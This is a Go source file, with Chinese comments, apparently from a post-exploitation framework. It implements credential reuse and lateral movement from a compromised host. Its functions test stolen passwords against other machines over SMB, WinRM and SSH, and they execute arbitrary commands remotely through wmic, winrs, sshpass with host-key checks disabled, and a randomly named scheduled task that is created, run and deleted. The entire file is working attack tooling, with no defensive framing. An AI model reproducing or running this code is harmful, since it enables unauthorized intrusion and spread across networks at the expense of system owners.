package collect

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"regexp"
	"strings"
)

// 凭据复用与横向执行：全部在【目标机】上发起。
//
// Windows 目标：net use / dir \\host\C$（SMB）、winrs（WinRM）、wmic/schtasks（远程执行）；
// Linux 目标：smbclient（SMB 探测）、sshpass + ssh（SSH 探测/执行）。
// 需要目标机自带对应客户端；缺失时返回明确原因（可用本机 impacket/crackmapexec 作为替代）。

var reHost = regexp.MustCompile(`^[A-Za-z0-9._:\-\[\]]{1,253}$`)

func shq(s string) string { return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'" }

// ReuseResult 是一条"目标机 → 其他主机"的凭据复用结果。
type ReuseResult struct {
	Host   string `json:"host"`
	Method string `json:"method"`
	OK     bool   `json:"ok"`
	Output string `json:"output"`
}

// ReuseCheck 在目标机上用给定凭据尝试访问 host（method: smb/winrm/ssh）。
func ReuseCheck(ctx context.Context, windows bool, run Runner, method, host, user, secret string) (bool, string) {
	method = strings.ToLower(strings.TrimSpace(method))
	host = strings.TrimSpace(host)
	if !reHost.MatchString(host) {
		return false, "主机名不合法"
	}
	if run == nil {
		return false, "执行通道不可用"
	}
	if windows {
		switch method {
		case "smb":
			cmd := fmt.Sprintf(`net use \\%s\IPC$ /user:%s %s >nul 2>&1 && (dir \\%s\C$ >nul 2>&1 && echo ADMIN_OK || echo AUTH_OK) & net use \\%s\IPC$ /delete >nul 2>&1`,
				host, QuoteWin(user), QuoteWin(secret), host, host)
			out := clean(run(ctx, cmd))
			if strings.Contains(out, "ADMIN_OK") {
				return true, "认证成功，且可访问 ADMIN$（C$ 可读）"
			}
			if strings.Contains(out, "AUTH_OK") {
				return true, "认证成功（无 C$ 权限）"
			}
			return false, clip(strings.TrimSpace(out), 400)
		case "winrm":
			cmd := fmt.Sprintf(`winrs -r:%s -u:%s -p:%s "cmd /c whoami" 2>&1`, host, QuoteWin(user), QuoteWin(secret))
			out := clean(run(ctx, cmd))
			low := strings.ToLower(out)
			if strings.Contains(low, "error") || strings.Contains(out, "拒绝") || strings.Contains(out, "失败") {
				return false, clip(strings.TrimSpace(out), 400)
			}
			if strings.Contains(out, `\`) {
				return true, clip(strings.TrimSpace(out), 400)
			}
			return false, clip(strings.TrimSpace(out), 400)
		case "ssh":
			return false, "Windows 目标未内置可自动输入密码的 SSH 客户端（可用本机 ssh/impacket）"
		default:
			return false, "未知方式: " + method
		}
	}
	// Linux / Unix 目标
	switch method {
	case "smb":
		if strings.TrimSpace(run(ctx, "command -v smbclient 2>/dev/null")) == "" {
			return false, "目标未安装 smbclient（Samba 客户端）"
		}
		cmd := fmt.Sprintf("smbclient -L %s -U %s -g 2>&1", host, shq(user+"%"+secret))
		out := clean(run(ctx, cmd))
		low := strings.ToLower(out)
		if strings.Contains(low, "logon_failure") || strings.Contains(low, "tree connect failed") {
			return false, clip(strings.TrimSpace(out), 400)
		}
		if strings.Contains(out, "Disk|") || strings.Contains(out, "IPC$") {
			return true, "认证成功（已列出共享）"
		}
		return false, clip(strings.TrimSpace(out), 400)
	case "ssh":
		if strings.TrimSpace(run(ctx, "command -v sshpass 2>/dev/null")) == "" {
			return false, "目标未安装 sshpass（无法自动输入密码；可用本机 ssh/impacket）"
		}
		cmd := fmt.Sprintf("sshpass -p %s ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5 %s@%s 'whoami' 2>&1",
			shq(secret), shq(user), host)
		out := clean(run(ctx, cmd))
		low := strings.ToLower(out)
		if strings.Contains(low, "permission denied") || strings.Contains(low, "could not resolve") || strings.Contains(low, "connection refused") {
			return false, clip(strings.TrimSpace(out), 400)
		}
		if strings.TrimSpace(out) != "" {
			return true, clip(strings.TrimSpace(out), 400)
		}
		return false, "无输出（连接超时或网络不可达）"
	case "winrm":
		return false, "Linux 目标无 WinRM 客户端（可用本机 evil-winrm）"
	default:
		return false, "未知方式: " + method
	}
}

// LateralExecResult 是横向执行结果。
type LateralExecResult struct {
	Method string `json:"method"`
	OK     bool   `json:"ok"`
	Output string `json:"output"`
}

func randToken(n int) string {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

// LateralExec 在目标机上用给定凭据对 host 执行命令。
// method: wmic | winrs | schtasks | ssh（windows 目标前三者；linux 目标仅 ssh）。
func LateralExec(ctx context.Context, windows bool, run Runner, method, host, user, secret, command string) (bool, string) {
	method = strings.ToLower(strings.TrimSpace(method))
	host = strings.TrimSpace(host)
	command = strings.TrimSpace(command)
	if !reHost.MatchString(host) {
		return false, "主机名不合法"
	}
	if command == "" {
		return false, "命令不能为空"
	}
	if len(command) > 4096 {
		return false, "命令过长（上限 4KB）"
	}
	if run == nil {
		return false, "执行通道不可用"
	}
	if windows {
		switch method {
		case "wmic":
			cmd := `wmic /node:` + QuoteWin(host) + ` /user:` + QuoteWin(user) + ` /password:` + QuoteWin(secret) +
				` process call create ` + QuoteWin(`cmd /c `+command) + ` 2>&1`
			out := clean(run(ctx, cmd))
			ok := strings.Contains(out, "ReturnValue = 0") || strings.Contains(strings.ToLower(out), "success")
			return ok, clip(strings.TrimSpace(out), 4000)
		case "winrs":
			cmd := `winrs -r:` + host + ` -u:` + QuoteWin(user) + ` -p:` + QuoteWin(secret) + ` ` + QuoteWin(`cmd /c `+command) + ` 2>&1`
			out := clean(run(ctx, cmd))
			low := strings.ToLower(out)
			ok := !strings.Contains(low, "winrs error") && !strings.Contains(low, "拒绝") && !strings.Contains(out, "失败")
			return ok, clip(strings.TrimSpace(out), 4000)
		case "schtasks":
			name := "Asp" + randToken(4)
			q := func(v string) string { return QuoteWin(v) }
			base := `schtasks /s ` + host + ` /u ` + q(user) + ` /p ` + q(secret)
			cmd := base + ` /create /tn ` + name + ` /tr ` + q(`cmd /c `+command) + ` /sc once /st 00:00 /f & ` +
				base + ` /run /tn ` + name + ` & ping -n 4 127.0.0.1 >nul & ` + base + ` /delete /tn ` + name + ` /f 2>&1`
			out := clean(run(ctx, cmd))
			low := strings.ToLower(out)
			ok := !strings.Contains(low, "error") && !strings.Contains(out, "错误") && !strings.Contains(out, "失败")
			return ok, clip(strings.TrimSpace(out), 4000)
		case "ssh":
			return false, "Windows 目标未内置可自动输入密码的 SSH 客户端"
		default:
			return false, "未知方式: " + method
		}
	}
	// Linux 目标：仅 SSH
	if method != "ssh" {
		return false, "Linux 目标的横向执行目前仅支持 ssh（wmic/winrs/schtasks 仅 Windows 目标）"
	}
	if strings.TrimSpace(run(ctx, "command -v sshpass 2>/dev/null")) == "" {
		return false, "目标未安装 sshpass（无法自动输入密码；可用本机 ssh/impacket）"
	}
	cmd := fmt.Sprintf("sshpass -p %s ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5 %s@%s %s 2>&1",
		shq(secret), shq(user), host, shq(command))
	out := clean(run(ctx, cmd))
	low := strings.ToLower(out)
	ok := !strings.Contains(low, "permission denied") && !strings.Contains(low, "connection refused") && strings.TrimSpace(out) != ""
	return ok, clip(strings.TrimSpace(out), 4000)
}
